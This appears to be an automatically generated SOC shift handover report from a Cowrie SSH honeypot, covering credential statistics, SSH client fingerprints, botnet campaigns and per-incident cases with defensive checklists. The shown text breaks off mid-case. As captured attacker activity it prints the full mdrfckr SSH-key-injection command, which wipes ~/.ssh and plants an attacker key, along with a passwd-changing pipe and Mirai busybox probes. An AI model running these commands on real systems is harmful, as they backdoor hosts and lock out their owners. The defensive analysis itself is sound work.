# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-11-29 |
| **Generated At** | 2026-11-29T19:47:38Z |
| **Shift Time** | 19:47 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **583** |
| Confirmed Threats | **524** |
| False Positives Filtered | **59** (10.1%) |
| Unique Attacker IPs | **214** |
| Countries of Origin | **53** |
| High Severity Cases | **384** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **199** |
| Malware Samples Analyzed | **94** HIGH · **258** MED · 370 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **2832** |
| Unique Credential Pairs | **2054** |
| Unique Usernames | **460** |
| Unique Passwords | **1438** |
| Successful Auth Pairs | **2629** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 995 |
| `ubuntu` | 705 |
| `admin` | 98 |
| `deploy` | 45 |
| `support` | 39 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `root3245gs5662d34111111111` | 99 |
| `123456` | 96 |
| `123` | 50 |
| `1234` | 34 |
| `12345678` | 33 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `root` | `root3245gs5662d34111111111` | 97 |
| `root` | `` | 32 |
| `support` | `support` | 28 |
| `telecomadmin` | `admintelecom` | 24 |
| `admin` | `admin` | 16 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `ubuntu` | `1q2w3e4r!` | `177.75.235.46` | 2026-11-29T02:55:30 |
| `root` | `Admin123*` | `200.174.115.18` | 2026-11-29T02:57:01 |
| `root` | `huHGPr616S97` | `200.174.115.18` | 2026-11-29T02:57:04 |
| `root` | `root3245gs5662d34111111111` | `200.174.115.18` | 2026-11-29T02:57:05 |
| `root` | `ygK3PJ51wvja` | `200.174.115.18` | 2026-11-29T02:57:09 |
| `ubuntu` | `1q2w3e4r!` | `10.0.0.73` | 2026-11-29T02:57:47 |
| `ubuntu` | `!1q2w3e` | `177.75.235.46` | 2026-11-29T02:58:35 |
| `root` | `Administrator1` | `10.0.0.73` | 2026-11-29T02:59:02 |
| `root` | `---fuck_you----` | `43.99.56.28` | 2026-11-29T02:59:50 |
| `sftp1` | `sftp1!@#` | `192.252.181.101` | 2026-11-29T03:00:21 |
| `ubuntu` | `!1q2w3e` | `10.0.0.73` | 2026-11-29T03:00:53 |
| `sftp1` | `1k5fQOcw965x` | `192.252.181.101` | 2026-11-29T03:00:55 |
| `root` | `root3245gs5662d34111111111` | `192.252.181.101` | 2026-11-29T03:00:58 |
| `sftp1` | `3PvzBXJdeYHh` | `192.252.181.101` | 2026-11-29T03:01:34 |
| `ubuntu` | `root!123` | `177.75.235.46` | 2026-11-29T03:01:39 |
| `root` | `123abc,` | `163.52.135.28` | 2026-11-29T03:02:04 |
| `root` | `QWer1234` | `101.47.8.113` | 2026-11-29T03:02:24 |
| `root` | `rCrz8AIxOo3P` | `101.47.8.113` | 2026-11-29T03:02:30 |
| `root` | `root3245gs5662d34111111111` | `101.47.8.113` | 2026-11-29T03:02:32 |
| `root` | `Z7Aj8cMvDDnU` | `101.47.8.113` | 2026-11-29T03:02:39 |
_… 2609 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **583** |
| Sessions with Fingerprint | **29** |
| Unique HASSH Fingerprints | **29** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| Go SSH scanner | 250 |
| libssh | 148 |
| OpenSSH | 14 |
| Paramiko (Python) | 3 |
| PuTTY | 2 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `2ec37a7cc8da...` | Mirai/variant | 179 | 2 |
| `03a80b21afa8...` | Modern SSH client | 114 | 47 |
| `f555226df196...` | Mirai/variant | 33 | 19 |
| `98ddc5604ef6...` | Modern SSH client | 15 | 2 |
| `7d01d047ace6...` | Mirai/variant | 13 | 4 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `2ec37a7cc8da...` | Go SSH scanner | 179 | 2 | Mirai/variant |
| `03a80b21afa8...` | libssh | 114 | 47 | Modern SSH client |
| `f555226df196...` | libssh | 33 | 19 | Mirai/variant |
| `98ddc5604ef6...` | Go SSH scanner | 15 | 2 | Modern SSH client |
| `7d01d047ace6...` | Go SSH scanner | 13 | 4 | Mirai/variant |
| `16443846184e...` | Go SSH scanner | 9 | 4 | Generic scanner |
| `eff4c24daffc...` | Go SSH scanner | 8 | 1 | Modern SSH client |
| `f1e5e9d24e5e...` | Go SSH scanner | 8 | 1 | Mirai/variant |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **193** |
| Campaign Clusters | **4** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 1 | 1 | `T1021.004, T1078, T1083, T1082` |
| **Mirai/IoT Botnet** | 🔴 HIGH | 5 | 1 | `T1105, T1083, T1140, T1059.004` |
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1082, T1592, T1105, T1059.004` |
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 107 | 61 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
```
cat /proc/cpuinfo | grep name | wc -l
```
```
echo -e "12345678\njeKQpqRElwpF\njeKQpqRElwpF"|passwd|bash
```
```
Enter new UNIX password:
```
Source IPs: `218.23.192.91`

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
enable
```
```
linuxshell
```
```
system
```
```
sh
```
```
ls /home; /bin/busybox BOTNET
```
Source IPs: `160.119.66.206`

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
enable
```
```
system
```
```
shell
```
```
sh
```
```
cat /proc/mounts; /bin/busybox VVOVA
```
Source IPs: `80.11.205.254`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **214** |
| Unique ASNs | **1** |
| High-Risk ASNs | **1** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 214 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (378)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-a4256480fd06

| Field | Detail |
|---|---|
| **Source IP** | `177.75.235[.]46` |
| **First Seen** | 2026-11-29 02:55 |
| **Last Seen** | 2026-11-29 02:55 |
| **Session Duration** | 24s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo xsec` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 02:55:16` | `cowrie.session.connect` |
| `2026-11-29 02:55:19` | `cowrie.client.version` |
| `2026-11-29 02:55:19` | `cowrie.client.kex` |
| `2026-11-29 02:55:30` | `cowrie.login.success` |
| `2026-11-29 02:55:37` | `cowrie.session.params` |
| `2026-11-29 02:55:37` | `cowrie.command.input` |
| `2026-11-29 02:55:40` | `cowrie.log.closed` |
| `2026-11-29 02:55:40` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `177.75.235[.]46` to AbuseIPDB if not already reported
- [ ] Block `177.75.235[.]46` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8edf71ab5d89

| Field | Detail |
|---|---|
| **Source IP** | `200.174.115[.]18` |
| **First Seen** | 2026-11-29 02:57 |
| **Last Seen** | 2026-11-29 02:57 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **Malware Analysis** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 (LOW) |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 02:57:00` | `cowrie.session.connect` |
| `2026-11-29 02:57:00` | `cowrie.client.version` |
| `2026-11-29 02:57:00` | `cowrie.client.kex` |
| `2026-11-29 02:57:01` | `cowrie.login.success` |
| `2026-11-29 02:57:02` | `cowrie.session.params` |
| `2026-11-29 02:57:02` | `cowrie.command.input` |
| `2026-11-29 02:57:02` | `cowrie.command.failed` |
| `2026-11-29 02:57:02` | `cowrie.log.closed` |
| `2026-11-29 02:57:03` | `cowrie.session.params` |
| `2026-11-29 02:57:03` | `cowrie.command.input` |
| `2026-11-29 02:57:03` | `cowrie.session.file_download` |
| `2026-11-29 02:57:03` | `cowrie.log.closed` |
| `2026-11-29 02:57:05` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `200.174.115[.]18` to AbuseIPDB if not already reported
- [ ] Block `200.174.115[.]18` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-eac50f1e9b15

| Field | Detail |
|---|---|
| **Source IP** | `200.174.115[.]18` |
| **First Seen** | 2026-11-29 02:57 |
| **Last Seen** | 2026-11-29 02:57 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 02:57:04` | `cowrie.session.connect` |
| `2026-11-29 02:57:04` | `cowrie.client.version` |
| `2026-11-29 02:57:04` | `cowrie.client.kex` |
| `2026-11-29 02:57:04` | `cowrie.login.success` |
| `2026-11-29 02:57:04` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `200.174.115[.]18` to AbuseIPDB if not already reported
- [ ] Block `200.174.115[.]18` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8b532c1d38a3

| Field | Detail |
|---|---|
| **Source IP** | `43.99.56[.]28` |
| **First Seen** | 2026-11-29 02:59 |
| **Last Seen** | 2026-11-29 02:59 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 02:59:49` | `cowrie.session.connect` |
| `2026-11-29 02:59:49` | `cowrie.client.version` |
| `2026-11-29 02:59:49` | `cowrie.client.kex` |
| `2026-11-29 02:59:50` | `cowrie.login.success` |
| `2026-11-29 02:59:51` | `cowrie.session.params` |
| `2026-11-29 02:59:51` | `cowrie.command.input` |
| `2026-11-29 02:59:51` | `cowrie.log.closed` |
| `2026-11-29 02:59:51` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `43.99.56[.]28` to AbuseIPDB if not already reported
- [ ] Block `43.99.56[.]28` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7936bf0d8736

| Field | Detail |
|---|---|
| **Source IP** | `192.252.181[.]101` |
| **First Seen** | 2026-11-29 03:00 |
| **Last Seen** | 2026-11-29 03:00 |
| **Session Duration** | 37s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **Malware Analysis** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 (LOW) |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:00:20` | `cowrie.session.connect` |
| `2026-11-29 03:00:20` | `cowrie.client.version` |
| `2026-11-29 03:00:21` | `cowrie.client.kex` |
| `2026-11-29 03:00:21` | `cowrie.login.success` |
| `2026-11-29 03:00:22` | `cowrie.session.params` |
| `2026-11-29 03:00:22` | `cowrie.command.input` |
| `2026-11-29 03:00:22` | `cowrie.command.failed` |
| `2026-11-29 03:00:23` | `cowrie.log.closed` |
| `2026-11-29 03:00:24` | `cowrie.session.params` |
| `2026-11-29 03:00:24` | `cowrie.command.input` |
| `2026-11-29 03:00:24` | `cowrie.session.file_download` |
| `2026-11-29 03:00:24` | `cowrie.log.closed` |
| `2026-11-29 03:00:58` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `192.252.181[.]101` to AbuseIPDB if not already reported
- [ ] Block `192.252.181[.]101` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-d783e73dcd0c

| Field | Detail |
|---|---|
| **Source IP** | `192.252.181[.]101` |
| **First Seen** | 2026-11-29 03:00 |
| **Last Seen** | 2026-11-29 03:00 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:00:54` | `cowrie.session.connect` |
| `2026-11-29 03:00:54` | `cowrie.client.version` |
| `2026-11-29 03:00:54` | `cowrie.client.kex` |
| `2026-11-29 03:00:55` | `cowrie.login.success` |
| `2026-11-29 03:00:56` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `192.252.181[.]101` to AbuseIPDB if not already reported
- [ ] Block `192.252.181[.]101` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-49b5a711ab02

| Field | Detail |
|---|---|
| **Source IP** | `163.52.135[.]28` |
| **First Seen** | 2026-11-29 03:02 |
| **Last Seen** | 2026-11-29 03:02 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo xsec` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:02:03` | `cowrie.session.connect` |
| `2026-11-29 03:02:03` | `cowrie.client.version` |
| `2026-11-29 03:02:03` | `cowrie.client.kex` |
| `2026-11-29 03:02:04` | `cowrie.login.success` |
| `2026-11-29 03:02:05` | `cowrie.session.params` |
| `2026-11-29 03:02:05` | `cowrie.command.input` |
| `2026-11-29 03:02:05` | `cowrie.log.closed` |
| `2026-11-29 03:02:05` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `163.52.135[.]28` to AbuseIPDB if not already reported
- [ ] Block `163.52.135[.]28` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-690bf697182a

| Field | Detail |
|---|---|
| **Source IP** | `101.47.8[.]113` |
| **First Seen** | 2026-11-29 03:02 |
| **Last Seen** | 2026-11-29 03:02 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **Malware Analysis** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 (LOW) |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:02:23` | `cowrie.session.connect` |
| `2026-11-29 03:02:23` | `cowrie.client.version` |
| `2026-11-29 03:02:23` | `cowrie.client.kex` |
| `2026-11-29 03:02:24` | `cowrie.login.success` |
| `2026-11-29 03:02:25` | `cowrie.session.params` |
| `2026-11-29 03:02:25` | `cowrie.command.input` |
| `2026-11-29 03:02:25` | `cowrie.command.failed` |
| `2026-11-29 03:02:25` | `cowrie.log.closed` |
| `2026-11-29 03:02:26` | `cowrie.session.params` |
| `2026-11-29 03:02:26` | `cowrie.command.input` |
| `2026-11-29 03:02:27` | `cowrie.session.file_download` |
| `2026-11-29 03:02:27` | `cowrie.log.closed` |
| `2026-11-29 03:02:32` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `101.47.8[.]113` to AbuseIPDB if not already reported
- [ ] Block `101.47.8[.]113` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-c26e0aaabe40

| Field | Detail |
|---|---|
| **Source IP** | `101.47.8[.]113` |
| **First Seen** | 2026-11-29 03:02 |
| **Last Seen** | 2026-11-29 03:02 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:02:29` | `cowrie.session.connect` |
| `2026-11-29 03:02:29` | `cowrie.client.version` |
| `2026-11-29 03:02:29` | `cowrie.client.kex` |
| `2026-11-29 03:02:30` | `cowrie.login.success` |
| `2026-11-29 03:02:30` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `101.47.8[.]113` to AbuseIPDB if not already reported
- [ ] Block `101.47.8[.]113` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e0b500988f65

| Field | Detail |
|---|---|
| **Source IP** | `165.154.147[.]69` |
| **First Seen** | 2026-11-29 03:05 |
| **Last Seen** | 2026-11-29 03:05 |
| **Session Duration** | 37s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **Malware Analysis** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 (LOW) |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:05:05` | `cowrie.session.connect` |
| `2026-11-29 03:05:05` | `cowrie.client.version` |
| `2026-11-29 03:05:05` | `cowrie.client.kex` |
| `2026-11-29 03:05:06` | `cowrie.login.success` |
| `2026-11-29 03:05:07` | `cowrie.session.params` |
| `2026-11-29 03:05:07` | `cowrie.command.input` |
| `2026-11-29 03:05:07` | `cowrie.command.failed` |
| `2026-11-29 03:05:07` | `cowrie.log.closed` |
| `2026-11-29 03:05:08` | `cowrie.session.params` |
| `2026-11-29 03:05:08` | `cowrie.command.input` |
| `2026-11-29 03:05:08` | `cowrie.session.file_download` |
| `2026-11-29 03:05:08` | `cowrie.log.closed` |
| `2026-11-29 03:05:42` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `165.154.147[.]69` to AbuseIPDB if not already reported
- [ ] Block `165.154.147[.]69` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-aa265e99b192

| Field | Detail |
|---|---|
| **Source IP** | `165.154.147[.]69` |
| **First Seen** | 2026-11-29 03:05 |
| **Last Seen** | 2026-11-29 03:05 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:05:39` | `cowrie.session.connect` |
| `2026-11-29 03:05:39` | `cowrie.client.version` |
| `2026-11-29 03:05:39` | `cowrie.client.kex` |
| `2026-11-29 03:05:40` | `cowrie.login.success` |
| `2026-11-29 03:05:40` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `165.154.147[.]69` to AbuseIPDB if not already reported
- [ ] Block `165.154.147[.]69` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8d71853783c6

| Field | Detail |
|---|---|
| **Source IP** | `201.124.184[.]136` |
| **First Seen** | 2026-11-29 03:08 |
| **Last Seen** | 2026-11-29 03:08 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **Malware Analysis** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 (LOW) |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:08:13` | `cowrie.session.connect` |
| `2026-11-29 03:08:13` | `cowrie.client.version` |
| `2026-11-29 03:08:13` | `cowrie.client.kex` |
| `2026-11-29 03:08:14` | `cowrie.login.success` |
| `2026-11-29 03:08:15` | `cowrie.session.params` |
| `2026-11-29 03:08:15` | `cowrie.command.input` |
| `2026-11-29 03:08:15` | `cowrie.command.failed` |
| `2026-11-29 03:08:15` | `cowrie.log.closed` |
| `2026-11-29 03:08:16` | `cowrie.session.params` |
| `2026-11-29 03:08:16` | `cowrie.command.input` |
| `2026-11-29 03:08:16` | `cowrie.session.file_download` |
| `2026-11-29 03:08:16` | `cowrie.log.closed` |
| `2026-11-29 03:08:19` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `201.124.184[.]136` to AbuseIPDB if not already reported
- [ ] Block `201.124.184[.]136` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9412b83c5ae3

| Field | Detail |
|---|---|
| **Source IP** | `201.124.184[.]136` |
| **First Seen** | 2026-11-29 03:08 |
| **Last Seen** | 2026-11-29 03:08 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:08:16` | `cowrie.session.connect` |
| `2026-11-29 03:08:16` | `cowrie.client.version` |
| `2026-11-29 03:08:16` | `cowrie.client.kex` |
| `2026-11-29 03:08:16` | `cowrie.login.success` |
| `2026-11-29 03:08:16` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `201.124.184[.]136` to AbuseIPDB if not already reported
- [ ] Block `201.124.184[.]136` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-bbb7fcbe976c

| Field | Detail |
|---|---|
| **Source IP** | `35.210.152[.]25` |
| **First Seen** | 2026-11-29 03:25 |
| **Last Seen** | 2026-11-29 03:25 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0[.]0 Safari/537.36, Accept-Encoding: gzip, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:25:55` | `cowrie.session.connect` |
| `2026-11-29 03:25:55` | `cowrie.login.success` |
| `2026-11-29 03:25:55` | `cowrie.session.params` |
| `2026-11-29 03:25:55` | `cowrie.command.input` |
